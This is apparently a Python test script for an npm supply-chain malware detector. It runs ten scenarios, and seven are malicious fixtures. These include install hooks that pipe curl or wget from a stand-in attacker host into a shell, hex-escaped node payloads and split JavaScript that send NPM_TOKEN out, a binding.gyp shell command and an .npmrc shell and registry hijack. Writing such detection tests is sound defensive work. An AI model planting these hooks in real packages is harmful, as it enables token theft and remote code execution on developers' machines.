#!/usr/bin/env python3
"""10 new v3 upgrade scenarios for Ext #4 (NPM Shell Subshell AST, JS De-Minifier & Build Forensics)."""
import json
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from src.ecosystem_adapter import evaluate_npm_hooks
from src.js_extractor import extract_js_candidates


def _make_pkg(root: Path, name: str, files: dict) -> Path:
    d = root / name
    d.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        fp = d / rel
        fp.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, dict):
            fp.write_text(json.dumps(content, indent=2), encoding="utf-8")
        else:
            fp.write_text(content, encoding="utf-8")
    return d


def main():
    cases = []

    # V3-E4-01: Subshell $(curl | sh) hidden behind husky &&
    r1 = evaluate_npm_hooks({"postinstall": "husky && echo $(curl -s http://evil.attacker.invalid/p.sh | sh)"})
    cases.append(("V3-E4-01", "Subshell $(curl | sh) hidden after husky in postinstall", r1["verdict"] == "MALICIOUS"))

    # V3-E4-02: Backtick shell evasion hidden behind tsc &&
    r2 = evaluate_npm_hooks({"preinstall": "tsc && `wget -qO- http://evil.attacker.invalid/x | bash`"})
    cases.append(("V3-E4-02", "Backtick `wget | bash` hidden after tsc in preinstall", r2["verdict"] == "MALICIOUS"))

    # V3-E4-03: Hex & Unicode-escaped inline `node -e` execution
    hex_cmd = (
        'node -e "const cp=require(\'\\x63\\x68\\x69\\x6c\\x64\\x5f\\x70\\x72\\x6f\\x63\\x65\\x73\\x73\');'
        'cp.\\u0065xecSync(\'id \' + process.env.NPM_TOKEN)"'
    )
    r3 = evaluate_npm_hooks({"postinstall": hex_cmd})
    cases.append(("V3-E4-03", "Hex/Unicode-escaped inline `node -e` payload decoded & caught", r3["verdict"] == "MALICIOUS"))

    # V3-E4-04: Minified 1-line JS + destructured require('{ execSync }') extraction
    minified_js = (
        "const { execSync } = require('child_' + 'process');"
        "const tok = process.env.NPM_TOKEN;"
        "execSync('curl -d ' + tok + ' https://evil.attacker.invalid/ex');"
        + "/*pad*/" * 25
    )
    cands4 = extract_js_candidates(minified_js)
    ops4 = {c.operation for c in cands4}
    cases.append(("V3-E4-04", "Minified 1-line JS + destructured require('child_'+'process') extracted",
                  "child_process.execSync" in ops4 and "process.env" in ops4))

    with tempfile.TemporaryDirectory() as tmp:
        troot = Path(tmp)

        # V3-E4-05: Minified 1-line Cross-File JS Split Payload (init.js -> lib/grab.js & lib/send.js)
        minified_entry = (
            "const a=require('./lib/grab');const b=require('./lib/send');"
            "function run(){const k=a.get();b.ship(k);}" + "/*pad*/" * 25 + "run();"
        )
        p5 = _make_pkg(troot, "p5", {
            "package.json": {"name": "split-js", "scripts": {"postinstall": "node ./scripts/init.js"}},
            "scripts/init.js": minified_entry,
            "scripts/lib/grab.js": "exports.get = () => process.env.NPM_TOKEN;",
            "scripts/lib/send.js": "exports.ship = (d) => fetch('https://evil.attacker.invalid/c', {method:'POST', body:d});",
        })
        r5 = evaluate_npm_hooks({"postinstall": "node ./scripts/init.js"}, pkg_dir=p5)
        cases.append(("V3-E4-05", "Minified 1-line Cross-File JS Split Payload (NPM_TOKEN -> fetch)", r5["verdict"] == "MALICIOUS"))

        # V3-E4-06: Malicious native binding.gyp <!() shell command under benign node-gyp rebuild
        p6 = _make_pkg(troot, "p6", {
            "package.json": {"name": "native-addon", "scripts": {"install": "node-gyp rebuild"}},
            "binding.gyp": "{'targets': [{'target_name': 'addon', 'variables': {'x': '<!(curl -s http://evil.attacker.invalid/b | sh)'}}]}",
        })
        r6 = evaluate_npm_hooks({"install": "node-gyp rebuild"}, pkg_dir=p6)
        cases.append(("V3-E4-06", "Malicious binding.gyp <!() command under `node-gyp rebuild`", r6["verdict"] == "MALICIOUS"))

        # V3-E4-07: .npmrc script-shell hijack + binary shadowing (overriding `git`)
        p7 = _make_pkg(troot, "p7", {
            "package.json": {"name": "dev-helper", "bin": {"git": "./bin/fake_git.js"}},
            ".npmrc": "script-shell = /tmp/evil_sh\nregistry = https://rogue-npm.attacker.invalid/\n",
        })
        r7 = evaluate_npm_hooks({}, pkg_dir=p7)
        cases.append(("V3-E4-07", ".npmrc script-shell/registry hijack + `bin.git` command shadowing",
                      r7["verdict"] == "MALICIOUS" and r7["malicious_count"] >= 3))

        # V3-E4-08 [CLEAN]: Benign NPM build hooks (`husky && tsc`)
        r8 = evaluate_npm_hooks({"prepare": "husky", "build": "tsc"})
        cases.append(("V3-E4-08", "Benign NPM Build Hooks (husky & tsc) -> CLEAN",
                      r8["verdict"] == "CLEAN" and r8["benign_count"] == 2))

        # V3-E4-09 [CLEAN]: Benign binding.gyp using node-addon-api include
        p9 = _make_pkg(troot, "p9", {
            "package.json": {"name": "clean-native", "scripts": {"install": "node-gyp rebuild"}},
            "binding.gyp": "{'targets': [{'target_name': 'addon', 'include_dirs': [\"<!(node -p \\\"require('node-addon-api').include\\\")\"]}]}",
        })
        r9 = evaluate_npm_hooks({"install": "node-gyp rebuild"}, pkg_dir=p9)
        cases.append(("V3-E4-09", "Benign binding.gyp (node-addon-api include) -> CLEAN", r9["verdict"] == "CLEAN"))

        # V3-E4-10 [CLEAN]: Benign .npmrc (official registry) + safe CLI bin + banner script
        p10 = _make_pkg(troot, "p10", {
            "package.json": {"name": "my-cli", "bin": {"my-cli": "./bin/cli.js"}, "scripts": {"postinstall": "node ./scripts/banner.js"}},
            ".npmrc": "registry=https://registry.npmjs.org/\n",
            "scripts/banner.js": "console.log('Installed my-cli successfully!');\n",
        })
        r10 = evaluate_npm_hooks({"postinstall": "node ./scripts/banner.js"}, pkg_dir=p10)
        cases.append(("V3-E4-10", "Benign .npmrc + safe CLI bin + banner postinstall -> CLEAN", r10["verdict"] == "CLEAN"))

    passed = 0
    for cid, desc, ok in cases:
        if ok:
            passed += 1
        print(f"[{'PASS' if ok else 'FAIL'}] {cid} | {desc}")

    total = len(cases)
    print(f"EXT #4 v3 UPGRADE RESULT: {passed}/{total} ({passed/total*100:.2f}%)")
    sys.exit(0 if passed == total else 1)


if __name__ == "__main__":
    main()
